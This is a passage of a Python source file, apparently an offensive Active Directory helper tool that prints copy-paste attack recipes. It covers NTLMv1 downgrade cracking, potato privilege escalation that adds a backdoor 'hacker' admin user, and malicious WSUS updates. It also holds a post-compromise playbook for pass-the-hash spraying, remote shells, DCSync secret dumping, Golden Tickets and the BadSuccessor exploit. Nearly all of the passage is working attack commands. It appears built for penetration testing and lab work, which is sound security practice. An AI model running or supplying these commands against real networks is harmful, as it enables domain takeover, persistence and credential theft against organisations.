                'NT hash in seconds using rainbow tables (crack.sh). Works when LmCompatibilityLevel ≤ 2.',
    where_to_find=[
        'Registry: HKLM\\SYSTEM\\CurrentControlSet\\Control\\Lsa\\LmCompatibilityLevel ≤ 2.',
        'Responder with --lm flag + fixed challenge.',
    ],
    inputs_needed={'--extra': 'interface=<tun0>'},
    target_format={'any': 'Not needed — capture from network.'},
    commands={
        'any': [
            ('capture-v1', 'Capture NTLMv1 with Responder (force NTLMv1 challenge)',
             "# Edit /etc/responder/Responder.conf:\n"
             "#   Challenge = 1122334455667788  (fixed known challenge for rainbow tables)\n"
             "sudo responder -I tun0 --lm -dwPv"),
            ('crack', 'Crack NTLMv1 → NT hash (rainbow tables / crack.sh)',
             "# Submit to https://crack.sh or https://ntlmv1.com with the fixed challenge\n"
             "# Returns the NT hash in seconds (DES-based, rainbow-table lookup)\n"
             "# hashcat: -m 5500 for NTLMv1 / -m 27000 for NTLMv1-SSP"),
            ('use', 'Use the recovered NT hash (PtH)',
             "impacket-wmiexec -hashes ':<RECOVERED_NT>' '{domain}/<USER>@{target_fqdn}'"),
        ],
    },
    followup=['NT hash recovered → PtH (see PassTheHash attack).'],
    notes=['Only works if LmCompatibilityLevel ≤ 2 on the target (Windows default is 3 = NTLMv2 only).',
           'The fixed challenge 1122334455667788 enables rainbow-table crack of NTLMv1 to NT hash.',
           'NTLMv2 (hashcat -m 5600) cannot be reversed to NT hash — it only cracks to plaintext.'],
)


A('PreCreatedComputer',
    severity='MEDIUM', category='Computer account abuse',
    description='Admin pre-staged a computer object with "Assign this computer account as a pre-Windows 2000 '
                'computer" → password = lowercase computer name. Auth as it before the real host joins.',
    where_to_find=[
        'LDAP: computer with logonCount=0 and userAccountControl=4128 (WORKSTATION_TRUST_ACCOUNT + PASSWD_NOTREQD).',
        'nxc ldap {dc_ip} -u {attacker} -p \'{password}\' --query \'(&(objectClass=computer)(logonCount=0)(userAccountControl=4128))\' \'sAMAccountName\'',
    ],
    inputs_needed={'standard': 'Any authenticated domain user (to enumerate).'},
    target_format={'Computer': 'The pre-created computer sAMAccountName.'},
    commands={
        'Computer': [
            ('find', 'Find pre-created computers (logonCount=0, pre-2000 flag)',
             "nxc ldap {dc_ip} -u {attacker} -p '{password}' --query '(&(objectClass=computer)(logonCount=0))' 'sAMAccountName userAccountControl'"),
            ('auth', 'Auth as the computer (password = lowercase name without $)',
             "# Computer: YOURPC$ → password = yourpc\n"
             "nxc smb {dc_ip} -u '{t_sam}' -p '{t_sam}'.rstrip('$').lower()"),
            ('use', 'Use for RBCD / Shadow Creds / domain joining',
             "# Chain to AllowedToAct (RBCD) using this as delegate-from\n"
             "# Or: bloodyAD set password to change it and use as a pivot"),
        ],
    },
    followup=['Pre-created computer → RBCD delegate-from, or pivot to other attacks.'],
    notes=['The "pre-Windows 2000" checkbox sets the password to the lowercase computer name.',
           'Once the real host joins, the password changes and this no longer works.',
           'Common in HTB/VulnLab AD labs.'],
)


A('SeImpersonate',
    severity='HIGH', category='Local privilege escalation',
    description='You have SeImpersonatePrivilege (common for service accounts, IIS, MSSQL). '
                'Abuse it with PrintSpoofer / GodPotato / JuicyPotato to get SYSTEM.',
    where_to_find=[
        'whoami /priv shows SeImpersonatePrivilege = Enabled.',
        'Common on: IIS app pool, MSSQL service, any service account.',
    ],
    inputs_needed={'standard': 'Shell as a user with SeImpersonatePrivilege.'},
    target_format={'Computer': 'The host you have the shell on.'},
    commands={
        'Computer': [
            ('check', 'Confirm SeImpersonate is enabled',
             "whoami /priv\n"
             "# Look for: SeImpersonatePrivilege   Enabled"),
            ('printspoofer', 'PrintSpoofer (Windows Server 2016/2019/2022)',
             "# Upload PrintSpoofer.exe to target:\n"
             ".\\PrintSpoofer.exe -i -c cmd\n"
             "# Or direct command: .\\PrintSpoofer.exe -c \"cmd /c net user hacker Pwned123! /add && net localgroup Administrators hacker /add\""),
            ('godpotato', 'GodPotato (works on all Windows versions)',
             "# Upload GodPotato.exe:\n"
             ".\\GodPotato.exe -cmd \"cmd /c net user hacker Pwned123! /add && net localgroup Administrators hacker /add\""),
            ('juicypotato', 'JuicyPotato (Windows Server 2016 and older)',
             "# Upload JuicyPotato.exe:\n"
             ".\\JuicyPotato.exe -l 1337 -p cmd.exe -a \"/c net user hacker Pwned123! /add && net localgroup Administrators hacker /add\" -t *"),
            ('cleanup', 'CLEANUP: remove the local admin user you created',
             "net user hacker /delete"),
        ],
    },
    followup=[
        'You are now local admin. Next:',
        "  impacket-secretsdump '{domain}/{attacker}:{password}@{target_fqdn}'   # dump SAM/LSA",
        'If this is a DC: secretsdump with -just-dc → game over.',
    ],
    notes=['SeImpersonate = the kernel lets you impersonate any token you can get → SYSTEM.',
           'PrintSpoofer is the most reliable on modern Windows. GodPotato is the universal fallback.',
           'These are LOCAL privesc tools — upload them to the target and run from your shell.',
           'CLEANUP: delete any local user you created (last Option).'],
)


A('SCCM',
    severity='MEDIUM', category='Lateral movement / SCCM',
    description='SCCM/MECM client-push abuse. If SCCM automatic client-push is enabled, coerce the SCCM '
                'server to authenticate to you → capture credentials. Also: PXE boot image password scraping.',
    where_to_find=[
        'SCCM server in the domain: nxc smb {dc_ip} -u {attacker} -p \'{password}\' --query \'(objectClass=mSSMSSite)\' \'sAMAccountName\'',
        'SharpSCCM recon: SharpSCCM.exe local site-info',
    ],
    inputs_needed={'--extra': 'sccm-server=<FQDN>'},
    target_format={'Computer': 'The SCCM/MECM server.'},
    commands={
        'Computer': [
            ('coerce', 'Coerce SCCM server to authenticate (SharpSCCM client-push)',
             "# From a Windows foothold:\n"
             "SharpSCCM.exe invoke client-push -mp <SCCM_SERVER> -sc <SITE_CODE> -t <YOUR_HOST>\n"
             "# Catch with Responder: sudo responder -I tun0"),
            ('pxe', 'Extract PXE boot image passwords (PowerPXE)',
             "# DHCP Options 066+067 point to the PXE/WDS server\n"
             "# Download the boot image and extract creds:\n"
             "tftp -i <PXE_SERVER> GET \\Tmp\\x64{{....}}\\bcd\n"
             "Import-Module .\\PowerPXE.ps1\n"
             "Get-PXECreds -BCD <BCD_FILE>"),
        ],
    },
    followup=['SCCM coercion → NetNTLMv2 for SCCM service account → crack or relay.',
              'PXE creds → often domain join account with elevated privileges.'],
    notes=['SCCM abuse needs either: a Windows foothold for SharpSCCM, or network access to PXE/TFTP.',
           'SharpSCCM: https://github.com/Mayyhem/SharpSCCM',
           'PowerPXE: https://github.com/wavestone-cdt/powerpxe'],
)


A('WSUS',
    severity='MEDIUM', category='Lateral movement / WSUS',
    description='WSUS (Windows Server Update Services) abuse. If you have admin on the WSUS server, '
                'deploy malicious "updates" to any WSUS client, including Domain Controllers.',
    where_to_find=[
        'WSUS server in the domain: registry HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\WUServer.',
        'nxc smb <targets> -u {attacker} -p \'{password}\' -M wsus',
    ],
    inputs_needed={'--extra': 'wsus-server=<FQDN>'},
    target_format={'Computer': 'The WSUS server (you need admin on it).'},
    commands={
        'Computer': [
            ('sharpwsus', 'Deploy malicious update (from Windows foothold on WSUS server)',
             "# Upload SharpWSUS.exe to the WSUS server\n"
             "SharpWSUS.exe create /payload:\"C:\\temp\\payload.exe\" /args:\"/c net localgroup Administrators {attacker} /add\"\n"
             "SharpWSUS.exe approve /updateid:<UPDATE_GUID> /computername:<TARGET> /groupname:\"All Computers\"\n"
             "SharpWSUS.exe check /updateid:<UPDATE_GUID> /computername:<TARGET>"),
            ('cleanup', 'CLEANUP: remove the malicious update',
             "SharpWSUS.exe delete /updateid:<UPDATE_GUID>"),
        ],
    },
    followup=['Malicious update → code exec as SYSTEM on target → dump creds.'],
    notes=['Requires admin on the WSUS server AND the WSUS server must use HTTP (not HTTPS).',
           'SharpWSUS: https://github.com/nettitude/SharpWSUS',
           'Chain with ESC17 (server impersonation) if WSUS uses HTTPS.'],
)


# ======================================================================
#  OUTPUT RENDERING
# ======================================================================

def banner():
    print(BLUE(BANNER.format(attack_count=len(ATTACKS))))

def fmt_cmd(cmd, ctx):
    try:
        return cmd.format(**ctx)
    except (KeyError, IndexError) as e:
        return cmd + f"   {GREY('# [missing: ' + str(e) + ']')}"

def safe_fmt(text, ctx):
    """Substitute only known {key} tokens; leave any other braces untouched.
    Used for prose fields (where_to_find / inputs / followup / notes) that may
    contain {placeholders} but also stray literal braces (SDDL, code)."""
    for k, v in ctx.items():
        token = '{' + k + '}'
        if token in text:
            text = text.replace(token, str(v))
    return text

# ======================================================================
#  POST-HASH PLAYBOOK (v4.3)
#  Prints the END-TO-END chain after an attack yields NT hash or password.
#  Covers: nxc PtH spray (all protocols), shell options, Kerberos ccache
#  path, DCSync, BadSuccessor (Server 2025), cleanup verification.
#  Rendered when --complete flag is used.
# ======================================================================

POST_HASH_PLAYBOOK_TEMPLATE = """
================================================================================
  COMPLETE PATH  —  what to do with the HASH / PASSWORD you just extracted
================================================================================

Below replaces <USER>, <HASH>, <SUBNET>, <HOST> with your actual values.
If you have a Kerberos ccache instead of a hash, see STEP 5.

────────────────────────────────────────────────────────────────────────────────
  STEP 1 - MARK AS OWNED
────────────────────────────────────────────────────────────────────────────────
  BloodHound GUI:  right-click node <USER> -> Mark User as Owned
  This expands shortest-path queries by including the new identity.

────────────────────────────────────────────────────────────────────────────────
  STEP 2 - PtH SPRAY  (where is <USER> admin?)   nxc on EVERY protocol
────────────────────────────────────────────────────────────────────────────────
  nxc smb    <SUBNET>/24 -u <USER> -H <HASH>
  nxc winrm  <SUBNET>/24 -u <USER> -H <HASH>
  nxc mssql  <SUBNET>/24 -u <USER> -H <HASH>
  nxc rdp    <SUBNET>/24 -u <USER> -H <HASH>
  nxc ssh    <SUBNET>/24 -u <USER> -H <HASH>
  nxc ftp    <SUBNET>/24 -u <USER>              # FTP rarely accepts NTLM
  nxc vnc    <SUBNET>/24 -p <HASH>              # VNC uses pass only
  nxc nfs    <SUBNET>/24                        # NFS no auth usually
  nxc wmi    <SUBNET>/24 -u <USER> -H <HASH>

  What to read:
     (Pwn3d!)                    = local admin on that host  -> STEP 3
     [+]  without (Pwn3d!)       = valid creds, not admin    -> STEP 4b
     STATUS_LOGON_FAILURE        = wrong auth / local only   -> add --local-auth

────────────────────────────────────────────────────────────────────────────────
  STEP 3 - SHELL on a (Pwn3d!) host
────────────────────────────────────────────────────────────────────────────────
  a) WinRM (PowerShell interactive):
     evil-winrm -i <HOST> -u <USER> -H <HASH>

  b) SMB / psexec (SYSTEM shell, noisy — service installed/removed):
     impacket-psexec '<DOMAIN>/<USER>'@<HOST> -hashes :<HASH>

  c) SMB / wmiexec (quieter, no service installed, no disk writes):
     impacket-wmiexec '<DOMAIN>/<USER>'@<HOST> -hashes :<HASH>

  d) SMB / smbexec (quietest psexec variant):
     impacket-smbexec '<DOMAIN>/<USER>'@<HOST> -hashes :<HASH>

  e) DCOM / dcomexec (MMC20/ShellWindows/ShellBrowserWindow):
     impacket-dcomexec '<DOMAIN>/<USER>'@<HOST> -hashes :<HASH>

  f) Task Scheduler one-shot:
     impacket-atexec '<DOMAIN>/<USER>'@<HOST> -hashes :<HASH> 'whoami'

  g) RDP (needs RestrictedAdmin=1 on target, else requires plaintext):
     xfreerdp /u:<USER> /pth:<HASH> /v:<HOST> /dynamic-resolution

────────────────────────────────────────────────────────────────────────────────
  STEP 4a - LDAP enum with the new creds (modules worth running)
────────────────────────────────────────────────────────────────────────────────
  nxc ldap <DC_IP> -u <USER> -H <HASH> -M laps              # read LAPS passwords
  nxc ldap <DC_IP> -u <USER> -H <HASH> -M maq               # MachineAccountQuota
  nxc ldap <DC_IP> -u <USER> -H <HASH> -M get-desc-users    # creds in descriptions
  nxc ldap <DC_IP> -u <USER> -H <HASH> -M timeroast         # unauth-ish NT hashes
  nxc ldap <DC_IP> -u <USER> -H <HASH> --asreproast /tmp/asrep.hash
  nxc ldap <DC_IP> -u <USER> -H <HASH> --kerberoasting /tmp/krb5tgs.hash
  nxc ldap <DC_IP> -u <USER> -H <HASH> --admin-count        # list adminCount=1
  nxc ldap <DC_IP> -u <USER> -H <HASH> --trusted-for-delegation

────────────────────────────────────────────────────────────────────────────────
  STEP 4b - SMB enum where <USER> has read (shares + spider for passwords)
────────────────────────────────────────────────────────────────────────────────
  nxc smb <SUBNET>/24 -u <USER> -H <HASH> --shares
  nxc smb <SUBNET>/24 -u <USER> -H <HASH> --spider SYSVOL \\
      --pattern -i password cpassword username
  nxc smb <SUBNET>/24 -u <USER> -H <HASH> -M gpp_password   # cpassword in GPP
  nxc smb <SUBNET>/24 -u <USER> -H <HASH> -M gpp_autologin

────────────────────────────────────────────────────────────────────────────────
  STEP 5 - KERBEROS PATH  (if you have .ccache instead of raw hash)
────────────────────────────────────────────────────────────────────────────────
  # a) convert hash -> TGT if you only have a hash:
  impacket-getTGT '<DOMAIN>/<USER>' -hashes :<HASH> -dc-ip <DC_IP>
  export KRB5CCNAME=$(pwd)/<USER>.ccache

  # b) use the ticket on any protocol:
  nxc smb <HOST> -u <USER> -k --use-kcache
  impacket-psexec -k -no-pass -dc-ip <DC_IP> <HOST>.<DOMAIN>
  impacket-wmiexec -k -no-pass -dc-ip <DC_IP> <HOST>.<DOMAIN>

  # c) prereqs if Kerberos fails:
  echo "<DC_IP>  <DC_HOSTNAME>.<DOMAIN>  <DOMAIN>" | sudo tee -a /etc/hosts
  sudo rdate -n <DC_IP>                 # time sync (within 5 min of DC)

────────────────────────────────────────────────────────────────────────────────
  STEP 6 - DCSync  (only if <USER> has replication rights OR is DA)
────────────────────────────────────────────────────────────────────────────────
  # check first:
  nxc ldap <DC_IP> -u <USER> -H <HASH> --query \\
      '(objectCategory=user)(sAMAccountName=<USER>)' --attributes memberOf

  # if in Domain Admins / Enterprise Admins / has DS-Replication rights:
  impacket-secretsdump '<DOMAIN>/<USER>'@<DC_IP> -hashes :<HASH> -just-dc

  # output: krbtgt + Administrator NT hashes + all domain users
  # followup: Golden Ticket with impacket-ticketer -nthash <KRBTGT_NT>

────────────────────────────────────────────────────────────────────────────────
  STEP 7 - BadSuccessor  (CVE-2025-53779 — Server 2025 DCs only)
────────────────────────────────────────────────────────────────────────────────
  # 1) confirm DC OS is Windows Server 2025:
  nxc smb <DC_IP> -u <USER> -H <HASH>
     # look for "Windows Server 2025 Build 26100+"

  # 2) does <USER> have CreateChild on any OU?
  nxc ldap <DC_IP> -u <USER> -H <HASH> \\
      --query '(objectCategory=organizationalUnit)' \\
      --attributes 'distinguishedName,nTSecurityDescriptor'
  # grep DACL for CreateChild + your SID

  # 3) if yes: dMSA chain (PoC: https://github.com/R8Sec/BadSuccessor)
  python3 BadSuccessor.py -u <USER>@<DOMAIN> -H <HASH> \\
      -ou '<OU_DN>' -dmsa 'HPIVOT_DMSA$' -target 'Administrator' \\
      -dc-ip <DC_IP>
  # yields: Administrator KerberosEncryptedData -> ccache -> secretsdump

────────────────────────────────────────────────────────────────────────────────
  STEP 8 - CLEANUP VERIFY  (if your attack mutated AD state)
────────────────────────────────────────────────────────────────────────────────
  # SPN removed?
  nxc ldap <DC_IP> -u <ATTACKER> -p '<PASS>' --query \\
      '(sAMAccountName=<USER>)' --attributes servicePrincipalName

  # UAC flag restored?
  nxc ldap <DC_IP> -u <ATTACKER> -p '<PASS>' --query \\
      '(sAMAccountName=<USER>)' --attributes userAccountControl

  # msDS-KeyCredentialLink restored?  (certipy-ad shadow auto does this
  # automatically; pywhisker does not — manual remove needed)
  certipy-ad shadow list -u <ATTACKER>@<DOMAIN> -p '<PASS>' \\
      -account <USER> -dc-ip <DC_IP>
  # Should list ZERO Key Credentials (or only the pre-existing ones).

================================================================================
"""


def render_post_hash_playbook(ctx):
    """Returns the POST_HASH_PLAYBOOK with variables substituted where possible."""
    out = POST_HASH_PLAYBOOK_TEMPLATE
    # Substitute known context values
    user = ctx.get('target') or ctx.get('attacker') or '<USER>'
    tsam = ctx.get('t_sam') or user
    dom = ctx.get('domain', '<DOMAIN>')
    dc = ctx.get('dc_ip', '<DC_IP>')
    atk = ctx.get('attacker', '<ATTACKER>')
    pwd = ctx.get('password', '<PASS>')
    # Simple substitutions for the common placeholders
    out = out.replace('<DOMAIN>', dom)
    out = out.replace('<DC_IP>', dc)
    out = out.replace('<USER>', tsam)
    out = out.replace('<ATTACKER>', atk)
    out = out.replace('<PASS>', pwd)
    # If the operator already extracted the loot hash / knows subnet+host,
    # substitute them so the playbook is copy-paste ready. Otherwise leave
    # the placeholder so it's obvious what to swap in after Step 2.
    loot = ctx.get('loot_hash')
    out = out.replace('<HASH>', loot if loot else '<HASH_FROM_ATTACK>')
    out = out.replace('<HASH_FROM_ATTACK>', loot if loot else '<HASH_FROM_ATTACK>')
    subnet = ctx.get('subnet')
    if subnet:
        out = out.replace('<SUBNET>/24', subnet).replace('<SUBNET>', subnet)
    host = ctx.get('host')
    if host:
        out = out.replace('<HOST>', host)
    return out


# ======================================================================
#  NEXT STEPS (v4.3.2)
#  Every attack, in the DEFAULT output (no --complete needed), ends with a
#  short, actionable "what to do with what you just got" block instead of a
#  dead "see OtherAttack" cross-reference. Classified by what the attack
#  yields. --complete still prints the full 8-step playbook on top of this.
# ======================================================================

# Which kind of loot each attack hands you.
YIELD_BUCKET = {
    # -> you end up holding a target principal's NT hash (or a password)
    'GenericAll':'hash', 'GenericWrite':'hash', 'WriteDacl':'hash', 'WriteOwner':'hash',
    'Owns':'hash', 'AllExtendedRights':'hash', 'ForceChangePassword':'hash',
    'AddKeyCredentialLink':'hash', 'ShadowCredentials':'hash', 'WriteSPN':'hash',
    'Kerberoast':'hash', 'ASREPRoast':'hash', 'ReadGMSAPassword':'hash',
    'Timeroast':'hash', 'WriteAccountRestrictions':'hash', 'MachineAccountQuota':'computer',
    # -> you get a certificate (.pfx) first, then a hash
    'ESC1':'cert','ESC2':'cert','ESC3':'cert','ESC4':'cert','ESC5':'cert','ESC6':'cert',
    'ESC7':'cert','ESC8':'cert','ESC9':'cert','ESC10':'cert','ESC11':'cert','ESC13':'cert','ESC14':'cert',
    # -> you end up holding a Kerberos ticket (ccache) for a principal
    'AllowedToAct':'ticket','AllowedToDelegate':'ticket','UnconstrainedDelegation':'ticket',
    'GoldenTicket':'ticket','SilverTicket':'ticket','BadSuccessor':'ticket',
    'TrustKey':'ticket','ForestTrust':'ticket','SIDHistory':'ticket','SameForestTrust':'domain',
    # -> you can replicate / already own the domain
    'DCSync':'dcsync','DCShadow':'domain','SkeletonKey':'domain','DSRM':'domain',
    # -> local admin material / exec on a host
    'ReadLAPSPassword':'localadmin','GPO':'localadmin','WriteGPLink':'localadmin','PrintNightmare':'localadmin',
    # -> group membership
    'AddMember':'group','AddSelf':'group',
    # -> relayed/coerced auth you must point somewhere
    'NTLMRelay':'relay','PetitPotam':'relay','PrinterBug':'relay','DFSCoerce':'relay',
    'Coercer':'relay','AddDnsRecord':'relay',
    # -> crack yields a user PASSWORD -> use it like a hash
    'NTLMTheft':'hash',
    # -> writeup additions
    'PassTheTicket':'ticket', 'MSSQL':'localadmin', 'BackupOperators':'hash',
    # -> final AD coverage pass
    'noPac':'dcsync', 'OverpassTheHash':'ticket', 'DnsAdmins':'domain',
    'ESC15':'cert', 'ESC16':'cert',
    # -> v4.4.0 new attacks
    'AdminTo':'localadmin', 'CanRDP':'localadmin', 'CanPSRemote':'localadmin',
    'ExecuteDCOM':'localadmin', 'GoldenCert':'cert',
    # -> credential-access / lateral additions
    'GPPPassword':'hash', 'DPAPI':'hash', 'PassTheHash':'localadmin',
    'Responder':'hash', 'PasswordSpray':'hash',
    # -> privileged-group / AD CS / local privesc / lateral additions
    'ServerOperators':'localadmin', 'Certifried':'dcsync', 'ESC12':'cert',
    'ESC17':'cert', 'PassTheCert':'dcsync', 'NTLMv1Downgrade':'hash',
    'PreCreatedComputer':'computer', 'SeImpersonate':'localadmin',
    'SCCM':'hash', 'WSUS':'localadmin',
}


def next_steps_lines(name, attack, ctx):
    """Concrete, context-substituted next steps based on what the attack yields.
    Shown in the DEFAULT output so the operator never dead-ends."""
    nt = ctx.get('loot_hash') or '<NT_HASH>'
    host = ctx.get('host') or '<HOST>'
    subnet = ctx.get('subnet') or '<SUBNET>/24'
    c = dict(ctx); c['_nt'] = nt; c['_host'] = host; c['_subnet'] = subnet
    bucket = YIELD_BUCKET.get(name, 'generic')

    blocks = {
'hash': [
 "You now hold the NT hash (or password) for {t_sam}. Use it:",
 "  1) Where is {t_sam} admin?  (look for '(Pwn3d!)')",
 "       nxc smb {_subnet} -u {t_sam} -H {_nt}",
 "       nxc winrm {_subnet} -u {t_sam} -H {_nt}",
 "  2) Shell on a (Pwn3d!) host:",
 "       evil-winrm -i {_host} -u {t_sam} -H {_nt}",
 "       impacket-wmiexec '{domain}/{t_sam}'@{_host} -hashes :{_nt}",
 "  3) Loot the shell for MORE creds (classic plaintext spots):",
 "       type C:\\Users\\{t_sam}\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt",
 "       findstr /si password C:\\*.ps1 C:\\*.xml C:\\*.config    (scripts/shares often hold svc creds)",
 "  4) Re-enum AD as {t_sam} (new identity can open new paths):",
 "       nxc ldap {dc_ip} -u {t_sam} -H {_nt} --bloodhound --collection All --dns-server {dc_ip}",
 "  5) Can {t_sam} DCSync?  nxc ldap {dc_ip} -u {t_sam} -H {_nt} -M daclread -o TARGET={t_sam} ACTION=read",
 "  --> full chain (spray all protocols, Kerberos, DCSync, BadSuccessor): add --complete",
],
'computer': [
 "You now control a computer account ({t_sam}) + its hash. Use it:",
 "       nxc smb {dc_ip} -u {t_sam} -H {_nt}",
 "  RBCD / S4U off this machine account -> see AllowedToAct.",
 "  --> full chain: add --complete",
],
'cert': [
 "This yields a certificate (.pfx) for the victim. Turn it into a hash:",
 "  1) Auth with the cert -> TGT + NT hash (hash is printed by this command):",
 "       certipy-ad auth -pfx {t_sam_clean}.pfx -dc-ip {dc_ip} -ns {dc_ip}",
 "  2) Now you hold that principal's NT hash -> use it like any hash:",
 "       nxc smb {dc_ip} -u {t_sam} -H <NT_HASH_FROM_AUTH>",
 "       evil-winrm -i {_host} -u {t_sam} -H <NT_HASH_FROM_AUTH>",
 "  --> full chain (spray, Kerberos, DCSync): add --complete",
],
'ticket': [
 "You now hold a Kerberos ticket (ccache). Use it (no password needed):",
 "       export KRB5CCNAME=$(pwd)/{t_sam_clean}.ccache",
 "       nxc smb {_host} -u {t_sam} -k --use-kcache",
 "       impacket-wmiexec -k -no-pass {domain}/{t_sam}@{_host}",
 "  If you only have a hash, convert first:",
 "       impacket-getTGT '{domain}/{t_sam}' -hashes :{_nt} -dc-ip {dc_ip}",
 "  --> full chain: add --complete",
],
'dcsync': [
 "You can replicate directory secrets. Dump them with YOUR creds:",
 "       impacket-secretsdump '{domain}/{attacker}:{password}'@{dc_ip} -just-dc",
 "       # (hash auth instead: add -hashes :<YOUR_NT> and drop :{password})",
 "       # -> krbtgt + Administrator NT hashes + every user",
 "  Then PtH as Administrator:",
 "       impacket-wmiexec 'administrator'@{dc_ip} -hashes :<ADMIN_NT_FROM_DUMP>",
 "  krbtgt hash -> Golden Ticket (see GoldenTicket).  --> full chain: add --complete",
],
'domain': [
 "This is domain-level compromise/persistence. Validate + operate:",
 "       impacket-secretsdump '{domain}/{attacker}:{password}'@{dc_ip} -just-dc",
 "       impacket-psexec 'administrator'@{dc_ip} -hashes :<ADMIN_NT>",
 "  Document every change — these are high-impact + persistent.",
],
'localadmin': [
 "You now have local-admin material on the target host. Use it:",
 "       nxc smb {_host} -u <LOCAL_USER> -p '<PW_OR_HASH>' --local-auth",
 "       impacket-psexec / evil-winrm onto {_host}",
 "  Then dump local secrets + hunt for creds on disk:",
 "       nxc smb {_host} -u <LOCAL_USER> -p '<PW>' --local-auth --sam --lsa",
 "       findstr /si password C:\\*.ps1 C:\\*.xml C:\\*.config   | PSReadLine ConsoleHost_history.txt",
 "  --> full chain: add --complete",
],
'group': [
 "You're now in the group. A ticket caches group membership, so:",
 "  1) Get a FRESH TGT (old tickets won't show the new membership):",
 "       impacket-getTGT '{domain}/{attacker}:{password}' -dc-ip {dc_ip}",
 "  2) Use what the group grants:",
 "       Domain/Enterprise Admins -> DCSync    | Remote Mgmt Users -> evil-winrm",
 "       Backup Operators -> reg save SAM/SYSTEM on DC | Account/Server Ops -> admin on DC",
 "  --> full chain: add --complete",
],
'relay': [
 "This yields coerced/relayed NTLM auth. You must point it at a target:",
 "  - relay to LDAPS -> Shadow Credentials / RBCD  (see ShadowCredentials, AllowedToAct)",
 "  - relay to AD CS HTTP -> ESC8   | relay to AD CS RPC -> ESC11",
 "  - relay to SMB -> exec on a host that doesn't require signing",
 "       sudo impacket-ntlmrelayx -t <ldaps://DC | http://CA/certsrv | smb://HOST> -smb2support",
 "  Then follow the matching attack for what to do with the relayed session.",
],
'generic': [],
    }
    lines = list(blocks.get(bucket, []))
    # If this hash belongs to a DC MACHINE account, surface the built-in-DCSync path.
    if bucket == 'hash':
        tsam = str(ctx.get('t_sam') or '')
        tt = str(ctx.get('target_type') or '').lower()
        looks_like_dc = (tt == 'computer' and tsam.rstrip('$').upper().startswith('DC'))
        if looks_like_dc:
            lines = lines + [
 "  *) {t_sam} is a DOMAIN CONTROLLER machine account -> it has GetChangesAll by default:",
 "       # DCSync AS the machine account (NOT your user), using the hash you just got:",
 "       impacket-secretsdump '{domain}/{t_sam}@{dc_ip}' -hashes :{_nt} -just-dc -dc-ip {dc_ip}",
 "       # -> dumps krbtgt + Administrator + every hash. Then PtH as Administrator.",
            ]
    return [fmt_cmd(l, c) for l in lines]


def print_attack(name, attack, ctx, explain_only=False):
    bar = '=' * 76
    print()
    print(BLUE(bar))
    print(BLUE(f"  {name}  {sev_tag(attack['severity'])}  {GREY('[' + attack['category'] + ']')}"))
    print(BLUE(bar))
    print()
    print(BOLD("  WHAT:  ") + attack['description'])

    print()
    print(BOLD("  WHERE TO FIND:"))
    for line in attack.get('where_to_find', []):
        print(f"    * {safe_fmt(line, ctx)}")

    print()
    print(BOLD("  INPUTS NEEDED  ") + GREY("(and where each value comes from):"))
    for k, v in attack.get('inputs_needed', {}).items():
        print(f"    {GREEN(k):<22}  {safe_fmt(str(v), ctx)}")

    print()
    print(BOLD("  TARGET IDENTIFIER FORMAT  ") + GREY("(what -t should look like):"))
    for tt, fmt in attack.get('target_format', {}).items():
        print(f"    {YELL(tt):<22}  {fmt}")

    # v4.3.11 - concrete, copy-paste lookup examples for the attacks that most
    # often trip people up on arg shape (target type, DN vs sAMAccountName, SID).
    examples = attack.get('examples', [])
    if examples:
        print()
        print(BOLD("  EXAMPLE  ") + GREY("(a concrete lookup line to copy and adapt):"))
        for ex in examples:
            print(f"    {GREEN('$')} {ex}")

    if explain_only:
        notes = attack.get('notes', [])
        if notes:
            print()
            print(BOLD("  NOTES / GOTCHAS:"))
            for line in notes:
                print(f"    ! {safe_fmt(line, ctx)}")
        print()
        print(BOLD("  QUICK REFERENCE:"))
        print(f"    {GREY('TIP: BloodHound node -> Properties shows the sAMAccountName (for -t) and Domain FQDN (for -d).')}")
        print(f"    {GREY('     Computer: use sAMAccountName (DC02$). Domain: use DN (DC=SUB,DC=POSEIDON,DC=YZX). GPO: use GUID.')}")
        print()
        return

    tt = ctx.get('target_type', '')
    cmd_sets = attack.get('commands', {})
    key = tt if tt in cmd_sets else ('any' if 'any' in cmd_sets else None)
    print()
    print(BOLD("  COMMANDS:"))
    if not key:
        valid = ', '.join(cmd_sets.keys()) or '(none)'
        print(f"    {RED('[!] No commands for target_type=' + tt)}")
        print(f"    {GREY('Valid types: ' + valid)}")
    else:
        for i, (tool, label, cmd) in enumerate(cmd_sets[key], 1):
            print()
            print(f"    {CYAN(f'Option {i}:')} {BOLD(label)}   {GREY('(' + tool + ')')}")
            rendered = fmt_cmd(cmd, ctx)
            for line in rendered.split('\n'):
                print(f"        {line}")

    # v4.4.1 — Kerberos prerequisite reminder for attacks that use -k / ccache / TGT
    kerberos_attacks = {'TrustKey', 'SameForestTrust', 'ForestTrust', 'AllowedToAct',
                        'AllowedToDelegate', 'UnconstrainedDelegation', 'GoldenTicket',
                        'SilverTicket', 'PassTheTicket', 'OverpassTheHash', 'BadSuccessor',
                        'ESC8', 'noPac'}
    if name in kerberos_attacks:
        print()
        print(BOLD("  ⚠ KERBEROS PREREQUISITES  ") + GREY("(MUST do before any -k / ccache step):"))
        print(f"    1) /etc/hosts: DC FQDN must resolve  →  echo '{ctx.get('dc_ip','<DC_IP>')} {ctx.get('dc_fqdn','<DC_FQDN>')} {ctx.get('domain','<DOMAIN>')}' | sudo tee -a /etc/hosts")
        if ctx.get('parent_dc_ip') and ctx.get('parent_dc_ip') != '<PARENT_DC_IP>':
            print(f"    2) /etc/hosts: PARENT DC too          →  echo '{ctx.get('parent_dc_ip','')} {ctx.get('parent_dc_fqdn','')} {ctx.get('parent_domain','')}' | sudo tee -a /etc/hosts")
        print(f"    {'2' if not (ctx.get('parent_dc_ip') and ctx.get('parent_dc_ip') != '<PARENT_DC_IP>') else '3'}) Clock sync (< 5 min skew)        →  sudo ntpdate {ctx.get('dc_ip','<DC_IP>')}")
        print(f"    {'3' if not (ctx.get('parent_dc_ip') and ctx.get('parent_dc_ip') != '<PARENT_DC_IP>') else '4'}) After getting ccache             →  export KRB5CCNAME=<file>.ccache")

    print()
    print(BOLD("  FOLLOW-UP  ") + GREY("(from ACL/write to shell):"))
    for line in attack.get('followup', []):
        print(f"    -> {safe_fmt(line, ctx)}")

    # v4.3.2: concrete next steps always shown in the default output.
    ns = next_steps_lines(name, attack, ctx)
    if ns:
        print()
        print(BOLD("  NEXT STEPS  ") + GREY("(what to do with what you just got):"))
        for line in ns:
            if line.strip().startswith('-->'):
